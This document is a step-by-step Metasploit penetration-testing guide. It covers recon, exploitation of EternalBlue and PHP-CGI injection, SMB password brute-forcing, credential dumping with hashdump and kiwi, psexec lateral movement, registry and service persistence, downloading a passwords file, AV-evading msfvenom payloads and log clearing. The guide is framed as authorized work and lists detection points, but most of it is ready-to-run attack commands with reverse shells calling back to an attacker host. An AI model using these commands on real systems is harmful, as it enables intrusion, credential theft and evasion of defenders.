# Real-World Penetration Testing with Metasploit

## Overview
This guide demonstrates professional penetration testing methodology using Metasploit in authorized real-world scenarios. It covers the complete attack chain from reconnaissance to exploitation, emphasizing how information gathered during recon directly informs attack strategies.

## Legal Authorization Framework
⚠️ **MANDATORY REQUIREMENTS**:
- **Signed penetration testing agreement** with explicit scope
- **Rules of engagement** document defining boundaries
- **Emergency contact information** for client systems
- **Data handling agreements** for sensitive information
- **Insurance coverage** for professional pen testing activities

**This guide is for authorized penetration testing only. Unauthorized access is illegal.**

## Phase 1: Pre-Engagement and Scoping

### Information Gathering (Passive OSINT)
Before touching target systems, gather intelligence through open sources:

```bash
# Company research
whois target-company.com
dig target-company.com ANY
nslookup -type=MX target-company.com

# Subdomain enumeration
sublist3r -d target-company.com
amass enum -passive -d target-company.com

# Social media and employee research
# Use tools like theHarvester, LinkedIn, company websites
theHarvester -d target-company.com -l 500 -b google,bing,linkedin
```

### Technology Stack Identification
```bash
# Web technology fingerprinting
whatweb http://target-company.com
wappalyzer-cli http://target-company.com

# SSL/TLS certificate analysis
sslscan target-company.com
testssl.sh target-company.com
```

## Phase 2: Active Reconnaissance with Metasploit

### Initialize Metasploit Framework
```bash
sudo systemctl start postgresql
sudo msfdb init
msfconsole

msf6 > workspace -a client_assessment_2025
msf6 > db_status
```

### Network Discovery and Host Enumeration
```bash
# Comprehensive network discovery
msf6 > db_nmap -sn 192.168.1.0/24
msf6 > hosts

# Service enumeration on live hosts
msf6 > db_nmap -sS -sV -O -A --script=default,vuln 192.168.1.0/24
msf6 > services

# Detailed port scanning for specific hosts
msf6 > db_nmap -p- --min-rate=1000 -T4 192.168.1.50
```

### Service-Specific Enumeration

#### SMB/NetBIOS Reconnaissance
```bash
msf6 > use auxiliary/scanner/smb/smb_version
msf6 auxiliary(scanner/smb/smb_version) > set RHOSTS 192.168.1.0/24
msf6 auxiliary(scanner/smb/smb_version) > run

# Enumerate SMB shares
msf6 > use auxiliary/scanner/smb/smb_enumshares
msf6 auxiliary(scanner/smb/smb_enumshares) > set RHOSTS 192.168.1.50
msf6 auxiliary(scanner/smb/smb_enumshares) > run

# SMB user enumeration
msf6 > use auxiliary/scanner/smb/smb_enumusers
msf6 auxiliary(scanner/smb/smb_enumusers) > set RHOSTS 192.168.1.50
msf6 auxiliary(scanner/smb/smb_enumusers) > run
```

#### Web Application Reconnaissance
```bash
# Directory/file enumeration
msf6 > use auxiliary/scanner/http/dir_scanner
msf6 auxiliary(scanner/http/dir_scanner) > set RHOSTS 192.168.1.100
msf6 auxiliary(scanner/http/dir_scanner) > set DICTIONARY /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
msf6 auxiliary(scanner/http/dir_scanner) > run

# Web server enumeration
msf6 > use auxiliary/scanner/http/http_version
msf6 auxiliary(scanner/http/http_version) > set RHOSTS 192.168.1.100
msf6 auxiliary(scanner/http/http_version) > run

# SSL certificate analysis
msf6 > use auxiliary/scanner/http/cert
msf6 auxiliary(scanner/http/cert) > set RHOSTS 192.168.1.100
msf6 auxiliary(scanner/http/cert) > set RPORT 443
msf6 auxiliary(scanner/http/cert) > run
```

#### Database Service Discovery
```bash
# MySQL enumeration
msf6 > use auxiliary/scanner/mysql/mysql_version
msf6 auxiliary(scanner/mysql/mysql_version) > set RHOSTS 192.168.1.0/24
msf6 auxiliary(scanner/mysql/mysql_version) > run

# MSSQL enumeration
msf6 > use auxiliary/scanner/mssql/mssql_ping
msf6 auxiliary(scanner/mssql/mssql_ping) > set RHOSTS 192.168.1.0/24
msf6 auxiliary(scanner/mssql/mssql_ping) > run
```

## Phase 3: Vulnerability Assessment and Mapping

### Analyze Reconnaissance Data
```bash
# Review collected data
msf6 > hosts -c address,name,os_name,os_flavor,purpose
msf6 > services -c address,port,proto,name,state,info
msf6 > vulns

# Export data for analysis
msf6 > db_export -f xml /tmp/recon_results.xml
```

### Correlate Services with Known Vulnerabilities
```bash
# Search for exploits based on discovered services
msf6 > search apache version:2.4.7
msf6 > search platform:windows smb
msf6 > search cve:2019-0708

# Example: Target running Windows Server 2008 with SMB
msf6 > search platform:windows type:exploit smb rank:excellent
```

### Intelligence-Driven Targeting

Based on recon findings, prioritize targets:

#### High-Value Targets Identified
1. **Domain Controller** (192.168.1.10)
   - Windows Server 2012
   - SMB open, potential MS17-010
   - LDAP service running

2. **Web Server** (192.168.1.100)
   - Apache 2.4.7 (outdated)
   - PHP 5.6 (end-of-life)
   - MySQL backend exposed

3. **Workstation** (192.168.1.50)
   - Windows 10 build 1607
   - SMB signing disabled
   - User "jsmith" identified via enumeration

## Phase 4: Exploitation Based on Recon Intelligence

### Scenario 1: Domain Controller Compromise

#### Using MS17-010 (EternalBlue) - Discovered via SMB enumeration
```bash
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 192.168.1.10
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST 192.168.1.200
msf6 exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/smb/ms17_010_eternalblue) > check
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit
```

### Scenario 2: Web Application Attack

#### Exploiting Apache/PHP vulnerabilities found during web recon
```bash
# Based on version enumeration showing PHP 5.6
msf6 > use exploit/multi/http/php_cgi_arg_injection
msf6 exploit(multi/http/php_cgi_arg_injection) > set RHOSTS 192.168.1.100
msf6 exploit(multi/http/php_cgi_arg_injection) > set TARGETURI /cgi-bin/php
msf6 exploit(multi/http/php_cgi_arg_injection) > exploit
```

### Scenario 3: Credential-Based Attack

#### Using enumerated usernames for targeted attacks
```bash
# Target user "jsmith" discovered during SMB enumeration
msf6 > use auxiliary/scanner/smb/smb_login
msf6 auxiliary(scanner/smb/smb_login) > set RHOSTS 192.168.1.50
msf6 auxiliary(scanner/smb/smb_login) > set SMBUser jsmith
msf6 auxiliary(scanner/smb/smb_login) > set PASS_FILE /usr/share/wordlists/rockyou.txt
msf6 auxiliary(scanner/smb/smb_login) > set STOP_ON_SUCCESS true
msf6 auxiliary(scanner/smb/smb_login) > run
```

## Phase 5: Post-Exploitation and Lateral Movement

### Domain Controller Post-Exploitation
```bash
# After successful DC compromise
meterpreter > getsystem
meterpreter > hashdump
meterpreter > load kiwi
meterpreter > creds_all

# Extract domain information
meterpreter > shell
C:\> net user /domain
C:\> net group "Domain Admins" /domain
C:\> nltest /dclist:
```

### Network Pivoting
```bash
# Add routes for internal network access
meterpreter > run autoroute -s 10.0.0.0/8
meterpreter > background

# Port forwarding for further attacks
msf6 > use auxiliary/server/socks_proxy
msf6 auxiliary(server/socks_proxy) > set VERSION 4a
msf6 auxiliary(server/socks_proxy) > run -j

# Configure proxychains for internal scanning
# Edit /etc/proxychains.conf: socks4 127.0.0.1 1080
```

### Credential Reuse Testing
```bash
# Test harvested credentials across network
msf6 > use exploit/windows/smb/psexec
msf6 exploit(windows/smb/psexec) > set RHOSTS 192.168.1.0/24
msf6 exploit(windows/smb/psexec) > set SMBUser administrator
msf6 exploit(windows/smb/psexec) > set SMBPass P@ssw0rd123
msf6 exploit(windows/smb/psexec) > exploit
```

## Phase 6: Persistence and Data Exfiltration

### Educational Persistence Examples
```bash
# Service-based persistence (remove after testing)
meterpreter > run persistence -S -U -X -i 10 -p 4444 -r 192.168.1.200

# Registry persistence (document for client)
meterpreter > reg setval -k HKLM\\software\\microsoft\\windows\\currentversion\\run -v backdoor -d 'C:\\temp\\backdoor.exe'
```

### Evidence Collection
```bash
# Document system information
meterpreter > sysinfo > /tmp/target1_sysinfo.txt
meterpreter > ps > /tmp/target1_processes.txt

# Collect sample sensitive data (with client permission)
meterpreter > search -f *.docx
meterpreter > search -f password*
meterpreter > download "C:\\Users\\jsmith\\Documents\\passwords.xlsx" /tmp/evidence/
```

## Real-World Attack Chains

### Chain 1: External Web → Internal Domain
1. **Recon**: Discovered Apache 2.4.7 with exposed /admin panel
2. **Initial Access**: PHP injection → web shell
3. **Privilege Escalation**: Local kernel exploit
4. **Lateral Movement**: Harvest credentials → PSExec to DC
5. **Persistence**: Domain admin access established

### Chain 2: Phishing → Internal Pivot
1. **Recon**: Employee email addresses via OSINT
2. **Initial Access**: Spear-phishing with macro payload
3. **Persistence**: WMI event subscription
4. **Discovery**: Network scanning via compromised host
5. **Lateral Movement**: Kerberoast attack → service account compromise

### Chain 3: External RDP → Domain Compromise
1. **Recon**: RDP service discovered on port 3389
2. **Initial Access**: Password spray against enumerated users
3. **Privilege Escalation**: Local admin via UAC bypass
4. **Credential Harvesting**: LSASS dump with Mimikatz
5. **Domain Compromise**: Golden ticket attack

## Defensive Detection Points

Understanding these attacks helps identify:

### Network-Level Indicators
- Unusual SMB traffic patterns
- Multiple failed authentication attempts
- Port scanning activities
- Abnormal DNS queries

### Host-Level Indicators
- New service installations
- Registry modifications
- Unusual process execution
- Credential dumping activities

### Application-Level Indicators
- SQL injection attempts
- Directory traversal attacks
- Unusual HTTP methods/headers
- Authentication bypass attempts

## Professional Reporting

### Executive Summary Template
- Business risk assessment
- Critical vulnerabilities found
- Potential impact scenarios
- Prioritized remediation roadmap

### Technical Findings
- Detailed vulnerability descriptions
- Proof-of-concept evidence
- Exploitation methodology
- Remediation steps

### Evidence Management
```bash
# Organize evidence systematically
mkdir -p /engagement/client_name_2025/{recon,exploitation,post_exploitation,evidence}

# Document command history
msf6 > makerc /engagement/client_name_2025/commands_executed.rc

# Export all database findings
msf6 > db_export -f xml /engagement/client_name_2025/metasploit_findings.xml
```

## Advanced Evasion Techniques

### AV Evasion
```bash
# Generate custom payloads
msf6 > use payload/windows/meterpreter/reverse_tcp
msf6 payload(windows/meterpreter/reverse_tcp) > generate -f exe -e x86/shikata_ga_nai -i 3 -o /tmp/payload.exe

# Use encoder chains
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.200 LPORT=4444 -e x86/shikata_ga_nai -i 5 -f exe > /tmp/encoded_payload.exe
```

### Living Off the Land
```bash
# PowerShell-based attacks
msf6 > use exploit/multi/script/web_delivery
msf6 exploit(multi/script/web_delivery) > set target 2
msf6 exploit(multi/script/web_delivery) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/script/web_delivery) > exploit
```

## Cleanup and Remediation

### System Cleanup Checklist
- [ ] Remove uploaded files/tools
- [ ] Delete created user accounts
- [ ] Remove persistence mechanisms
- [ ] Clear log entries (document first)
- [ ] Restore modified configurations

### Client Handoff
- [ ] Detailed remediation guide
- [ ] Timeline for fix implementation
- [ ] Retest scheduling
- [ ] Security awareness recommendations
- [ ] Long-term security program advice

---

**Professional Note**: This methodology represents real-world penetration testing practices. Always operate within legal boundaries and maintain detailed documentation for client deliverables and legal protection.